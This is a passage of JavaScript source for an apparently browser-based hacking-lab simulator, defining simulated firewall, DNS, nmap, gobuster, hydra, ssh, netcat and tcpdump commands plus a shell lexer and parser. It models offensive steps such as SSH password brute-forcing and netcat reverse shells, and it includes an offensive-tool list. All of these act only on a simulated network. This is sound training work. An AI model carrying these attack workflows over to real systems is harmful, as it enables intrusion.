        if (a[2] && a[2] !== "incoming") return done(`Default ${a[2]} policy changed to '${a[1]}'`);
        F.def = a[1] === "allow" ? "allow" : "deny";
        F.touched = true;
        return done(`Default incoming policy changed to '${F.def}'
(be sure to update your rules accordingly)`);
      case "status":
      case void 0:
        x.out(`Status: ${F.on ? c.green("active") : "inactive"}
`);
        if (F.on) {
          x.out(`Default: ${F.def} (incoming), allow (outgoing)

     To                         Action       From
     --                         ------       ----
`);
          F.rules.forEach((r, i) => x.out(`[${lpad(i + 1, 2)}] ${show(r)}
`));
        }
        if (F.bans.size) x.out(`
Banned by fail2ban: ${[...F.bans].join(", ")}
`);
        return 0;
      case "delete": {
        const i = +a[1];
        if (i) {
          if (!F.rules[i - 1]) throw E("ERROR: Could not delete non-existent rule");
          F.rules.splice(i - 1, 1);
        } else {
          const r = rule(a[1], a.slice(2));
          const k = F.rules.findIndex((q) => q.act === r.act && q.port === r.port && q.from === r.from);
          if (k < 0) throw E("Could not delete non-existent rule");
          F.rules.splice(k, 1);
        }
        return done("Rule deleted");
      }
      case "insert":
      case "prepend": {
        const ins = a[0] === "insert", r = ins ? rule(a[2], a.slice(3)) : rule(a[1], a.slice(2));
        F.rules.splice(ins ? +a[1] - 1 : 0, 0, r);
        return done("Rule inserted" + (F.on ? "" : ' (firewall is inactive: run "ufw enable")'));
      }
      case "allow":
      case "deny":
      case "reject":
      case "limit": {
        const r = rule(a[0], a.slice(1));
        const i = F.rules.findIndex((q) => q.act !== r.act && q.from === "any" && (q.port === r.port || r.port === "any"));
        F.rules.push(r);
        done("Rule added" + (F.on ? "" : ' (firewall is inactive: run "ufw enable")'));
        if (i >= 0 && r.from !== "any") x.out(c.yellow(`note: rule ${i + 1} matches first, so this new rule has no effect on port ${F.rules[i].port}.
      Rules are read top to bottom. Use: ufw insert 1 ${a.join(" ")}
`));
        return 0;
      }
      default:
        throw E("usage: ufw enable|disable|status|default|allow|deny|insert|delete");
    }
  });
  def("fail2ban-client", (x) => {
    x.root();
    if (!x.h.svc.fail2ban?.active) throw E("ERROR  Failed to access socket path: Is fail2ban running?");
    if (x.args[0] === "set" && x.args.includes("unbanip")) {
      x.h.fw.bans.delete(x.args.at(-1));
      x.w.emit("fw", {});
      return x.out("1\n");
    }
    if (x.args[0] === "set" && x.args.includes("banip")) {
      x.h.fw.bans.add(x.args.at(-1));
      x.w.emit("fw", { host: x.h.name });
      return x.out("1\n");
    }
    x.out(`Status for the jail: sshd
|- Currently failed: ${Object.values(x.h.fails).flat().length}
\`- Banned IP list: ${[...x.h.fw.bans].join(" ")}
`);
  });
  def("ip ifconfig", (x) => {
    if (x.args[0]?.[0] === "r") {
      x.h.ips.forEach((i, k) => x.out(`${k ? "" : `default via ${net24(i)}.1 dev eth0
`}${net24(i)}.0/24 dev eth${k} proto kernel scope link src ${i}
`));
      return;
    }
    x.out(`1: lo: <LOOPBACK,UP> mtu 65536
    inet 127.0.0.1/8 scope host lo
`);
    x.h.ips.forEach((i, k) => x.out(`${k + 2}: eth${k}: <BROADCAST,MULTICAST,UP> mtu 1500
    inet ${c.cyan(i)}/24 brd ${net24(i)}.255 scope global eth${k}
`));
  });
  def("ping", async (x) => {
    const { f, _ } = opt(x.args, "c W i");
    const t2 = _[0];
    if (!t2) throw E("usage: ping [-c count] host");
    const ip = x.w.resolve(t2, x.h);
    if (!ip) throw E(`ping: ${t2}: Name or service not known`, 2);
    const h2 = ip === "127.0.0.1" ? x.h : x.w.byIp(ip), up = h2 && !h2.down && !h2.isolated && (h2 === x.h || x.h.ips.some((i) => x.w.routable(i, ip)));
    x.out(`PING ${t2} (${ip}) 56(84) bytes of data.
`);
    const n = +(f.c || 1e6);
    let ok = 0;
    for (let i = 1; i <= n; i++) {
      await x.sleep(i === 1 ? 100 : 900);
      if (up) {
        ok++;
        x.out(`64 bytes from ${ip}: icmp_seq=${i} ttl=63 time=${(0.3 + Math.random()).toFixed(2)} ms
`);
        x.w.pkt({ src: x.w.srcIp(x.h, ip), dst: ip, proto: "ICMP", info: `Echo (ping) request seq=${i}`, data: "abcdefghijklmnop" });
      }
    }
    x.out(`
--- ${t2} ping statistics ---
${n} packets transmitted, ${ok} received, ${Math.round(100 - ok / n * 100)}% packet loss
`);
    return ok ? 0 : 1;
  });
  def("dig nslookup host", (x) => {
    const a = x.args.filter((q) => q[0] !== "+" && q[0] !== "-");
    const types = ["A", "MX", "TXT", "NS", "ANY", "AXFR"];
    const type = (a.find((q) => types.includes(q.toUpperCase())) || "A").toUpperCase(), n = a.find((q) => !types.includes(q.toUpperCase()) && q[0] !== "@");
    if (!n) throw E(`usage: ${x.name} name [TYPE]`);
    const Z = x.w.zone || {};
    let R = (Z[n] || []).filter((r) => type === "ANY" || r[0] === type);
    if (type === "A" && !R.length && x.w.resolve(n, x.h)) R = [["A", x.w.resolve(n, x.h)]];
    if (type === "AXFR") R = x.w.axfr ? Object.entries(Z).flatMap(([k, v]) => v.map((r) => [r[0], r[1], k])) : [];
    x.w.pkt({ src: x.h.ips[0], dst: "10.10.10.2", proto: "DNS", info: `Standard query ${type} ${n}`, data: n });
    if (x.args.includes("+short")) return x.out(R.map((r) => r[1]).join("\n") + (R.length ? "\n" : ""));
    x.out(`;; QUESTION SECTION:
;${n}.		IN	${type}

`);
    if (!R.length) {
      x.out(`;; status: ${type === "AXFR" ? "REFUSED (zone transfer not allowed)" : "NXDOMAIN"}
`);
      return 1;
    }
    x.out(`;; ANSWER SECTION:
${R.map((r) => `${r[2] || n}.	300	IN	${r[0]}	${r[1]}`).join("\n")}
`);
  });
  def("whois", (x) => {
    const r = x.w.whois?.[x.args[0]];
    if (!r) throw E(`No match for "${x.args[0] || ""}".`);
    x.out(r + "\n");
  });
  var PORTN = { 21: "ftp", 22: "ssh", 25: "smtp", 53: "domain", 80: "http", 443: "https", 445: "microsoft-ds", 3306: "mysql", 5432: "postgresql", 6379: "redis", 8080: "http-proxy", 8443: "https-alt", 31337: "Elite" };
  var COMMON = [21, 22, 23, 25, 53, 80, 110, 139, 143, 443, 445, 993, 3306, 3389, 5432, 6379, 8e3, 8080, 8443];
  def("nmap", async (x) => {
    const { f, _ } = opt(x.args.flatMap((a) => /^-T\d$/.test(a) ? ["--T=" + a[2]] : /^-(sS|sT|sV|sC|sn|Pn|sU)$/.test(a) ? ["--" + a.slice(1)] : a === "-p-" ? ["--p=1-65535"] : /^-p.+/.test(a) ? ["--p=" + a.slice(2)] : a === "-p" ? ["-p"] : /^-oN$/.test(a) ? ["--oN"] : [a]), "p oN top-ports script");
    if (!_.length) throw E("usage: nmap [-sV] [-sS] [-p ports] [-T0-5] target");
    if (f.sS && x.u.uid !== 0) throw E("You requested a scan type which requires root privileges. (try sudo)\nQUITTING!");
    const T = +(f.T ?? 3);
    let ports = COMMON;
    if (f.p) {
      ports = null;
      const R = String(f.p).split(",").map((r) => {
        const [a, b] = r.split("-").map(Number);
        return [a, b || a];
      });
      if (R.some((r) => !r[0])) throw E("nmap: bad port specification");
      ports = (n) => R.some((r) => n >= r[0] && n <= r[1]);
      ports.count = R.reduce((a, r) => a + r[1] - r[0] + 1, 0);
      ports.list = R.flatMap((r) => r[1] - r[0] < 40 ? Array.from({ length: r[1] - r[0] + 1 }, (_2, i) => r[0] + i) : []);
    }
    const tgt = [];
    for (const t2 of _) {
      if (t2.includes("/")) {
        for (const h2 of Object.values(x.w.hosts)) for (const i of h2.ips) if (inCidr(i, t2)) tgt.push([i, i]);
      } else {
        const ip = x.w.resolve(t2, x.h);
        if (!ip) x.out(`Failed to resolve "${t2}".
`);
        else tgt.push([t2, ip]);
      }
    }
    let all = "";
    const out = (s2) => {
      all += strip(s2);
      x.out(s2);
    };
    out(`Starting Nmap 7.95 ( https://nmap.org ) at ${lsDate(Date.now())}
`);
    let up = 0;
    const t0 = Date.now();
    const noise = f.sn ? 1 : { 0: 0.2, 1: 0.4, 2: 1, 3: 4, 4: 8, 5: 14 }[T] * (f.sV || f.A ? 1.5 : 1) * (f.sS ? 0.6 : 1) * (ports.count > 1e3 ? 2 : 1);
    for (const [name, ip] of tgt) {
      await x.sleep({ 0: 6e3, 1: 4e3, 2: 2500, 3: 900, 4: 400, 5: 200 }[T]);
      const h2 = ip === "127.0.0.1" ? x.h : x.w.byIp(ip), src = x.h.ips.find((i) => x.w.routable(i, ip));
      if (!h2 || h2.down || h2.isolated || !src && h2 !== x.h) {
        if (!_.join().includes("/")) out(`Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
`);
        continue;
      }
      up++;
      out(`Nmap scan report for ${name}${name !== ip ? ` (${ip})` : ""}
Host is up (0.00${rand(21, 89)}s latency).
`);
      if (f.sn) {
        out("\n");
        continue;
      }
      const cand = typeof ports === "function" ? [.../* @__PURE__ */ new Set([...ports.list, ...Object.values(h2.svc).map((s2) => s2.port).filter((p) => p && ports(p))])].sort((a, b) => a - b) : [...ports, ...f.p ? [] : []];
      const n = typeof ports === "function" ? ports.count : 1e3;
      const list = [];
      let filt = 0;
      for (const p of cand) {
        const r = x.w.reach(x.h, ip, p);
        if (r.state === "open") list.push([p, "open", r.svc]);
        else if (r.state === "filtered") {
          filt++;
          if (typeof ports === "function" && n < 20) list.push([p, "filtered"]);
        } else if (typeof ports === "function" && n < 20) list.push([p, "closed"]);
      }
      const hidden = n - list.length;
      if (hidden > 0) out(`Not shown: ${hidden} ${filt ? "filtered" : "closed"} tcp ports (${filt ? "no-response" : "reset"})
`);
      if (list.length) {
        out(`${pad("PORT", 10)}${pad("STATE", 9)}${pad("SERVICE", 14)}${f.sV || f.A ? "VERSION" : ""}
`);
        for (const [p, st, s2] of list) out(`${pad(p + "/tcp", 10)}${(st === "open" ? c.green : c.dim)(pad(st, 9))}${pad(PORTN[p] || "unknown", 14)}${(f.sV || f.A) && s2 ? `${s2.product} ${s2.version}` : ""}
`);
      }
      if (f.O || f.A) out(`OS details: ${h2.os}
`);
      out("\n");
      if (h2 !== x.h) {
        x.w.log(h2, "fw", `kernel: [UFW AUDIT] IN=eth0 SRC=${src} DST=${ip} PROTO=TCP SYN probes=${n}`, { ip: src, type: "scan", sev: noise > 3 ? "med" : "low", noise });
        for (const p of cand.slice(0, 12)) x.w.pkt({ src, dst: ip, proto: "TCP", sport: 51234, dport: p, info: `51234 \u2192 ${p} [SYN]`, data: "" });
      }
    }
    out(`Nmap done: ${_.join().includes("/") ? 256 : tgt.length} IP address${tgt.length === 1 ? "" : "es"} (${up} host${up === 1 ? "" : "s"} up) scanned in ${((Date.now() - t0) / 1e3 + 0.2).toFixed(2)} seconds
`);
    if (f.oN && f.oN !== true) x.write(f.oN, all);
  });
  def("curl wget", async (x) => {
    const { f, _ } = opt(x.args, "X request d data data-urlencode H header b cookie o A user-agent c m u");
    const url = _[0];
    if (!url) throw E("curl: no URL specified");
    let body2 = f.d ?? f.data ?? "";
    const H = { "User-Agent": f.A || f["user-agent"] || "curl/8.9.1" };
    const D = [];
    x.args.forEach((a, i) => {
      if (a === "--data-urlencode") {
        const [k, v] = x.args[i + 1].split(/=(.*)/s);
        D.push(`${k}=${encodeURIComponent(v ?? "")}`);
      }
      if (a === "-H") {
        const [k, v] = x.args[i + 1].split(/:\s*/);
        H[k] = v;
      }
      if (a === "-d" || a === "--data") D.push(x.args[i + 1]);
    });
    if (D.length) body2 = D.join("&");
    let u = url;
    if (f.G) {
      u += (u.includes("?") ? "&" : "?") + body2;
      body2 = "";
    }
    const cookies = Object.fromEntries((f.b || f.cookie || "").split(/;\s*/).filter(Boolean).map((k) => k.split(/=(.*)/s)));
    let method = f.X || f.request || (body2 ? "POST" : f.I ? "HEAD" : "GET"), r;
    for (let i = 0; i < 4; i++) {
      await x.sleep(120);
      r = await x.w.http(x.h, { url: u, method, body: body2, headers: H, cookies });
      if (f.L && r.headers?.Location) {
        u = new URL(r.headers.Location, /^http/.test(u) ? u : "http://" + u).href;
        method = "GET";
        body2 = "";
        continue;
      }
      break;
    }
    if (!r.status) throw E(`curl: (7) ${r.err}`, 7);
    if (f.i || f.I || f.v) x.out(`HTTP/1.1 ${r.status}
${Object.entries(r.headers).map(([k, v]) => `${c.blue(k)}: ${v}`).join("\n")}

`);
    if (f.I) return;
    const o = f.o || f.O && basename(u) || x.name === "wget" && (basename(u) || "index.html");
    if (o) {
      x.write(o, r.body || "");
      x.out(`saved ${o} (${(r.body || "").length} bytes)
`);
    } else x.out((r.body || "") + (r.body?.endsWith("\n") ? "" : "\n"));
  });
  def("gobuster", async (x) => {
    const { f, _ } = opt(x.args, "u w x t b");
    if (_[0] !== "dir" || !f.u || !f.w) throw E("usage: gobuster dir -u URL -w WORDLIST [-x php,txt]");
    const W = wl(x, f.w), base = f.u.replace(/\/$/, "");
    x.out(`===============================================================
Gobuster v3.6
[+] Url:       ${base}
[+] Wordlist:  ${f.w} (${W.length} words)
===============================================================
`);
    for (const w of W) for (const e of ["", ...f.x ? f.x.split(",").map((q) => "." + q) : []]) {
      await x.sleep(45);
      const r = await x.w.http(x.h, { url: `${base}/${w}${e}`, headers: { "User-Agent": "gobuster/3.6" } });
      if (!r.status) throw E(`Error: ${r.err}`);
      if (r.status !== 404) x.out(`${pad("/" + w + e, 24)} (Status: ${(r.status < 300 ? c.green : c.yellow)(r.status)}) [Size: ${(r.body || "").length}]${r.headers.Location ? ` [--> ${r.headers.Location}]` : ""}
`);
    }
    x.out("===============================================================\nFinished\n");
  });
  def("hydra", async (x) => {
    const { f, _ } = opt(x.args, "l L p P t s");
    let [t2, proto] = _;
    const m2 = (t2 || "").match(/^(\w+):\/\/(.+)$/);
    if (m2) {
      proto = m2[1];
      t2 = m2[2];
    }
    if (!t2 || !(f.l || f.L) || !(f.p || f.P)) throw E("usage: hydra -l USER -P WORDLIST ssh://TARGET");
    if (proto && proto !== "ssh") throw E("hydra: this lab supports the ssh module");
    const ip = x.w.resolve(t2, x.h);
    if (!ip) throw E(`hydra: could not resolve ${t2}`);
    const U = f.L ? wl(x, f.L) : [f.l], P = f.P ? wl(x, f.P) : [f.p];
    x.out(`Hydra v9.5 - for legal purposes only
[DATA] attacking ssh://${t2}:22/ (${U.length} user(s), ${P.length} password(s))
`);
    let got = 0, n = 0;
    outer: for (const u of U) for (const p of P) {
      await x.sleep(110);
      const r = x.w.reach(x.h, ip, 22);
      if (r.state !== "open") {
        x.out(c.red(`[ERROR] could not connect to ssh://${ip}:22 - ${r.state === "filtered" ? "Timeout: the target stopped answering you" : "Connection refused"}
`));
        return 255;
      }
      if (++n % 25 === 0) x.out(c.dim(`[STATUS] ${n} tries done
`));
      const a = r.host.sshAuth(u, { pass: p }, r.src);
      if (a.reason === "method") {
        x.out(c.red("[ERROR] target ssh://" + ip + ":22/ does not support password authentication.\n"));
        return 255;
      }
      if (a.ok) {
        r.host.procs = r.host.procs.filter((q) => q.pid !== a.pid);
        r.host.conns = r.host.conns.filter((q) => q.pid !== a.pid);
        got++;
        x.out(`[22][ssh] host: ${c.green(t2)}   login: ${c.green(u)}   password: ${c.green(p)}
`);
        if (!f.L) break outer;
        break;
      }
    }
    x.out(`1 of 1 target completed, ${got} valid password${got === 1 ? "" : "s"} found
`);
    return got ? 0 : 1;
  });
  def("ssh", async (x) => {
    const { f, _ } = opt(x.args, "i p l o");
    const [t2, ...r] = _;
    if (!t2) throw E("usage: ssh [-i key] user@host [command]");
    const [un, hn] = t2.includes("@") ? t2.split("@") : [f.l || x.sh.f.u.name, t2];
    const ip = x.w.resolve(hn, x.h);
    if (!ip) throw E(`ssh: Could not resolve hostname ${hn}: Name or service not known`, 255);
    await x.sleep(300);
    const z = x.w.reach(x.h, ip, +(f.p || 22));
    if (z.state !== "open") {
      if (z.state !== "closed") await x.sleep(900);
      throw E(`ssh: connect to host ${hn} port ${f.p || 22}: ${z.state === "closed" ? "Connection refused" : z.state === "filtered" ? "Connection timed out" : "No route to host"}`, 255);
    }
    let res = null;
    const kp = f.i ? x.path(f.i) : x.sh.f.u.home + "/.ssh/id_ed25519", kn = x.fs.get(kp);
    if (f.i && !kn) x.err(`Warning: Identity file ${f.i} not accessible: No such file or directory.
`);
    if (kn) {
      if (!x.fs.can(x.u, kp, "r")) x.err(`Load key "${f.i}": Permission denied
`);
      else if (kn.mode & 63) x.err(c.red(`@@@ WARNING: UNPROTECTED PRIVATE KEY FILE! @@@
Permissions 0${(kn.mode & 511).toString(8)} for '${kp}' are too open. This private key will be ignored.
`));
      else {
        const id = kn.content.match(/^KEY-[\w-]+$/m)?.[0];
        if (id) {
          const a = z.host.sshAuth(un, { key: id }, z.src);
          if (a.ok) res = a;
        }
      }
    }
    if (!res) {
      if (z.host.sshConf?.passwordauthentication === "no") throw E(`${un}@${hn}: Permission denied (publickey).`, 255);
      for (let i = 0; i < 3 && !res; i++) {
        const p = await x.prompt(`${un}@${hn}'s password: `, true);
        if (p == null) return 255;
        await x.sleep(300);
        const a = z.host.sshAuth(un, { pass: p }, z.src);
        if (a.ok) res = a;
        else x.err(i < 2 ? "Permission denied, please try again.\n" : `${un}@${hn}: Permission denied (publickey,password).
`);
      }
      if (!res) return 255;
    }
    if (r.length) {
      const q = await x.w.run(z.host, un, r.join(" "));
      z.host.procs = z.host.procs.filter((p) => p.pid !== res.pid);
      z.host.conns = z.host.conns.filter((p) => p.pid !== res.pid);
      x.out(q.out);
      return q.code;
    }
    if (x.sh.quiet) return 0;
    x.out(`${c.dim(`Linux ${z.host.name} 6.1.0-28-amd64 x86_64`)}
${z.host.motd ? z.host.motd + "\n" : ""}`);
    x.sh.push(z.host, un, { via: "ssh", pid: res.pid });
  });
  def("scp", async (x) => {
    const { f, _ } = opt(x.args, "i P");
    if (_.length < 2) throw E("usage: scp [-i key] user@host:/remote/file localfile (or the other way round)");
    const [a, b] = _, rem = a.includes(":") ? a : b, [who, rp] = rem.split(/:(.*)/);
    const [un, hn] = who.split("@");
    const o = { v: "" };
    const sub = { ...x, out: (s2) => o.v += s2 };
    const path = rp || ".";
    const ip = x.w.resolve(hn, x.h), z = ip && x.w.reach(x.h, ip, 22);
    if (!z || z.state !== "open") throw E(`scp: could not connect to ${hn}`);
    if (a.includes(":")) {
      const cmd = [...f.i ? ["-i", f.i] : [], who, `cat ${path}`];
      const rc = await COMMANDS.ssh.run({ ...sub, args: cmd });
      if (rc) throw E(o.v.trim() || "scp: failed");
      const l = x.path(b), d = x.fs.get(l)?.type === "d" ? b.replace(/\/$/, "") + "/" + basename(path) : b;
      x.write(d, o.v);
    } else {
      const s2 = x.read(a);
      const rc = await COMMANDS.ssh.run({ ...sub, args: [...f.i ? ["-i", f.i] : [], who, "pwd"] });
      if (rc) throw E("scp: failed");
      const u = z.host.users[un];
      const p = norm(path, u.home, u.home), q = z.host.fs.get(p)?.type === "d" ? p + "/" + basename(a) : p;
      if (!z.host.fs.canCreate(u, q)) throw E(`scp: ${path}: Permission denied`);
      z.host.fs.put(q, s2, { owner: un });
    }
    x.out(`${pad(basename(path), 30)} 100%  ${(o.v || "").length || ""} bytes
`);
    x.w.emit("scp", { path, host: hn });
  });
  def("nc ncat netcat", async (x) => {
    const { f, _ } = opt(x.args, "p e w");
    if (f.l) {
      const port = +(f.p || _[0]);
      if (!port) throw E("usage: nc -lvnp PORT");
      if (port < 1024 && x.u.uid !== 0) throw E("nc: Permission denied (ports below 1024 need root)");
      const K2 = x.h.ips.map((i) => `${i}:${port}`);
      if (K2.some((k) => x.w.listeners.has(k))) throw E("nc: Address already in use");
      let got = null;
      const L = { accept: (g) => got = g };
      K2.forEach((k) => x.w.listeners.set(k, L));
      x.out(`listening on [any] ${port} ...
`);
      x.w.emit("listen", { port });
      try {
        while (!got) await x.sleep(150);
      } finally {
        K2.forEach((k) => x.w.listeners.delete(k));
      }
      x.out(`connect to [${x.h.ips[0]}] from (UNKNOWN) [${got.src}] 40822
`);
      x.sh.push(got.h, got.user, { cwd: got.cwd, via: "nc", pid: got.pid });
      return 0;
    }
    const [t2, p] = _, ip = t2 && x.w.resolve(t2, x.h);
    if (!ip || !p) throw E("usage: nc [-zv] host port   or   nc -lvnp port");
    if (f.e) return x.sh.reverse(t2, +p, x);
    const r = x.w.reach(x.h, ip, +p);
    if (r.state !== "open") {
      if (r.state === "filtered") await x.sleep(800);
      throw E(`${t2} [${ip}] ${p} : ${r.state === "closed" ? "Connection refused" : "Connection timed out"}`);
    }
    x.out(f.z || f.v ? `${t2} [${ip}] ${p} (${PORTN[p] || "?"}) open
` : "");
    if (!f.z) x.out(r.svc.banner || (r.svc.name === "ssh" ? `SSH-2.0-OpenSSH_${r.svc.version} Debian
` : `${r.svc.product} ${r.svc.version}
`));
  });
  def("python3 python", async (x) => {
    if (x.args.join(" ").startsWith("-m http.server")) {
      const port = +(x.args[2] || 8e3);
      const K2 = x.h.ips.map((i) => `${i}:${port}`);
      const L = { http: (q) => x.out(`${q.from} - - [${hms(Date.now())}] "${q.method} ${q.path} HTTP/1.1" 200 -
`) };
      K2.forEach((k) => x.w.listeners.set(k, L));
      x.out(`Serving HTTP on 0.0.0.0 port ${port} (http://0.0.0.0:${port}/) ...
`);
      x.w.emit("listen", { port, http: true });
      try {
        for (; ; ) await x.sleep(300);
      } finally {
        K2.forEach((k) => x.w.listeners.delete(k));
      }
    }
    const m2 = x.args.join(" ").match(/pty\.spawn/);
    if (m2) return 0;
    throw E('python3: only "python3 -m http.server PORT" is available in this lab');
  });
  def("tcpdump", async (x) => {
    x.root();
    const { f, _ } = opt(x.args, "i c w r s");
    const port = _.indexOf("port") >= 0 ? +_[_.indexOf("port") + 1] : null, host = _.indexOf("host") >= 0 ? _[_.indexOf("host") + 1] : null;
    const max = +(f.c || 1e9);
    let n = 0, at = x.w.packets.length;
    x.out(`listening on ${f.i || "eth0"}, link-type EN10MB (Ethernet)
`);
    while (n < max) {
      await x.sleep(150);
      for (; at < x.w.packets.length && n < max; at++) {
        const p = x.w.packets[at];
        if (![p.src, p.dst].some((i) => x.h.ips.includes(i)) || port && p.sport !== port && p.dport !== port || host && p.src !== host && p.dst !== host) continue;
        n++;
        x.out(`${hms(p.t)} IP ${p.src}.${p.sport ?? ""} > ${p.dst}.${p.dport ?? ""}: ${p.proto} ${p.info}
`);
        if (f.A && p.data) x.out(p.data + "\n");
      }
    }
  });
  def("submit", (x) => {
    const v = x.args[0];
    if (!v) throw E("usage: submit FLAG{...}");
    const r = { v, ok: false, msg: "That flag is not valid." };
    x.w.emit("flag", r);
    x.out((r.ok ? c.green : c.red)(r.msg) + "\n");
    return r.ok ? 0 : 1;
  });
  def("isolate", (x) => {
    x.root();
    const [n, off] = x.args, h2 = x.w.hosts[n];
    if (!h2) throw E(`usage: isolate HOST [off]. Hosts: ${Object.keys(x.w.hosts).join(", ")}`);
    h2.isolated = off !== "off";
    x.w.log(h2, "sys", `edr: host network isolation ${h2.isolated ? "ON" : "OFF"}`, { type: "isolate", sev: "low" });
    x.w.emit("fw", { host: n });
    x.w.emit("isolate", { host: n, on: h2.isolated });
    x.out(`${n}: network isolation ${h2.isolated ? c.yellow("ON") : c.green("OFF")}
`);
  });
  def("newip", async (x) => {
    x.out("Switching to another lab address...\n");
    await x.sleep(4e3);
    const last = +x.h.ips[0].split(".")[3];
    x.h.ips[0] = `10.10.14.${last + rand(3, 20) > 250 ? 9 : last + rand(3, 20)}`;
    x.out(`eth0 is now ${c.cyan(x.h.ips[0])}
`);
    x.w.emit("hosts");
  });
  def("neofetch fastfetch", (x) => {
    const art = ["                   -.", "                  .o+.", "                 `ooo/", "                `+oooo:", "               `+oooooo:", "               -+oooooo+:", "             `/:-:++oooo+:", "            `/++++/+++++++:", "           `/++++++++++++++:", "          `/+++ooooooooooooo/`", "         ./ooosssso++osssssso+`", "        .oossssso-````/ossssss+`", "       -osssssso.      :ssssssso.", "      :osssssss/        osssso+++.", "     /ossssssss/        +ssssooo/-", "   `/ossssso+/:-        -:/+osssso+-", "  `+sso+:-`                 `.-/+oso:", " `++:.                           `-/+/", " .`                                 `/"];
    const h2 = x.h, up = "1 hour, " + (12 + h2.name.length * 7 % 48) + " mins";
    const info = [
      `${c.accent(c.bold("root"))}@${c.accent(c.bold(h2.name))}`,
      c.accent("-----------------"),
      `${c.accent("OS")}: ${h2.os}`,
      `${c.accent("Kernel")}: 6.13.8-zen1-1-zen`,
      `${c.accent("Uptime")}: ${up}`,
      `${c.accent("Packages")}: 383 (pacman)`,
      `${c.accent("Shell")}: bash 5.2.37`,
      `${c.accent("WM")}: Breachpoint (tiling)`,
      `${c.accent("Theme")}: ${DESKTOP.theme}`,
      `${c.accent("Terminal")}: breach-term`,
      `${c.accent("CPU")}: AMD Ryzen 5 7500F (sim)`,
      `${c.accent("Memory")}: 333MiB / 3869MiB`,
      `${c.accent("Local IP")}: ${h2.ips[0]}`,
      "",
      `${c.accent("Scope")}: TAyriBox lab network only`,
      [c.dim, c.red, c.green, c.yellow, c.blue, c.magenta, c.cyan, c.bold].map((f) => f("\u2588\u2588\u2588")).join("")
    ];
    const n = Math.max(art.length, info.length);
    for (let k = 0; k < n; k++) x.out(c.accent(pad(art[k] || "", 38)) + "  " + (info[k] || "") + "\n");
  });
  var OFFENSIVE_BIN = ["nmap", "gobuster", "hydra", "john", "hashcat", "whois", "submit", "hashid", "newip"];
  var BASE_BIN = Object.keys(COMMANDS).filter((k) => !COMMANDS[k].builtin && ![...OFFENSIVE_BIN, "bash", "sh", "dash", "isolate"].includes(k));

  // src/engine/shell.js
  var ShErr = class extends Error {
    constructor(m2, code = 1) {
      super(m2);
      this.code = code;
    }
  };
  function lex(line) {
    const toks = [];
    let i = 0, w = null;
    const push = () => {
      if (w) {
        toks.push({ w });
        w = null;
      }
    };
    const add2 = (t2, q) => {
      w ??= [];
      const l = w[w.length - 1];
      if (l && l.q === q) l.t += t2;
      else w.push({ t: t2, q });
    };
    while (i < line.length) {
      const ch = line[i];
      if (/\s/.test(ch)) {
        push();
        if (ch === "\n") toks.push({ op: ";" });
        i++;
        continue;
      }
      if (ch === "#" && !w) {
        while (i < line.length && line[i] !== "\n") i++;
        continue;
      }
      if (ch === "'") {
        const e = line.indexOf("'", i + 1);
        if (e < 0) throw new ShErr("unexpected EOF while looking for matching `''");
        add2(line.slice(i + 1, e), "s");
        i = e + 1;
        continue;
      }
      if (ch === '"') {
        let s2 = "";
        i++;
        while (i < line.length && line[i] !== '"') {
          if (line[i] === "\\" && /["\\$`]/.test(line[i + 1] || "")) {
            if (line[i + 1] === "$") {
              add2(s2, "d");
              s2 = "";
              add2("$", "s");
            } else s2 += line[i + 1];
            i += 2;
          } else s2 += line[i++];
        }
        if (i >= line.length) throw new ShErr("unexpected EOF while looking for matching `\"'");
        add2(s2, "d");
        i++;
        continue;
      }
      if (ch === "\\") {
        if (line[i + 1] === "\n") {
          i += 2;
          continue;
        }
        add2(line[i + 1] ?? "", "s");
        i += 2;
        continue;
      }
      if (ch === "$" && line[i + 1] === "(") {
        let d = 1, j = i + 2;
        while (j < line.length && d) {
          if (line[j] === "(") d++;
          if (line[j] === ")") d--;
          j++;
        }
        add2(line.slice(i, j), "");
        i = j;
        continue;
      }
      const m2 = line.slice(i).match(/^(2>&1|2>>|2>|>&2|>&|&>|>>|>|<|\|\||&&|\||;|&)/);
      if (m2 && !(m2[1][0] === "2" && w)) {
        push();
        toks.push({ op: m2[1] });
        i += m2[1].length;
        continue;
      }
      add2(ch, "");
      i++;
    }
    push();
    return toks;
  }
  function parse(line) {
    const list = [];
    let pipe = [], cmd = { words: [], redir: [] }, join = ";";
    const endCmd = () => {
      if (cmd.words.length || cmd.redir.length) pipe.push(cmd);
      cmd = { words: [], redir: [] };
    };
    const endPipe = (op) => {
      endCmd();
      if (pipe.length) list.push({ pipe, join });
      else if (op !== ";") throw new ShErr(`syntax error near unexpected token \`${op}'`, 2);
      pipe = [];
      join = op === "&" ? ";" : op;
    };
    const T = lex(line);
    for (let i = 0; i < T.length; i++) {
      const t2 = T[i];
      if (t2.w) {
        cmd.words.push(t2.w);
        continue;
      }
      if (t2.op === "|") {
        endCmd();
        if (!pipe.length) throw new ShErr("syntax error near unexpected token `|'", 2);
      } else if (["&&", "||", ";", "&"].includes(t2.op)) endPipe(t2.op);
      else if (t2.op === "2>&1" || t2.op === ">&2") cmd.redir.push({ op: t2.op });
      else {
        const n = T[++i];
        if (!n?.w) throw new ShErr("syntax error near unexpected token `newline'", 2);
        cmd.redir.push({ op: t2.op, w: n.w });
      }
    }
    endPipe(";");
    return list;
  }
  var Shell = class {
    constructor(world, host, user, o = {}) {
      this.w = world;
      this.quiet = o.quiet;
      this.frames = [];
      this.hist = [];
      this.last = 0;
      this.push(host, user, { cwd: o.cwd, env: o.env, via: o.via });
    }
    push(h2, user, o = {}) {
      const u = h2.users[user];
      const cwd = o.cwd || (h2.fs.get(u.home) ? u.home : "/");
      this.frames.push({ h: h2, u, env: { HOME: u.home, USER: user, SHELL: "/bin/bash", PATH: "/usr/local/bin:/usr/bin:/bin", ...o.env || {} }, ...o, cwd });
    }
    get f() {
      return this.frames[this.frames.length - 1];
    }
    get ps1() {
      const f = this.f;
      const d = f.cwd === f.u.home ? "~" : f.cwd.startsWith(f.u.home + "/") && f.u.home !== "/" ? "~" + f.cwd.slice(f.u.home.length) : f.cwd;
      return { user: f.u.name, host: f.h.name, dir: d, root: f.u.uid === 0 };
    }
    path(p) {
      return norm(p, this.f.cwd, this.f.u.home);
    }
    checkAlive(out) {
      while (this.frames.length > 1 && this.f.pid && (!this.f.h.procs.some((p) => p.pid === this.f.pid) || this.f.h.isolated)) {
        const f = this.frames.pop();
        out(c.red(`Connection to ${f.h.name} closed by remote host.
`));
        this.last = 255;
        return false;
      }
      return true;
    }
    async expand(words, io) {
      const out = [];
      for (const parts of words) {
        let s2 = "", glob = false, quoted = false, split = null;
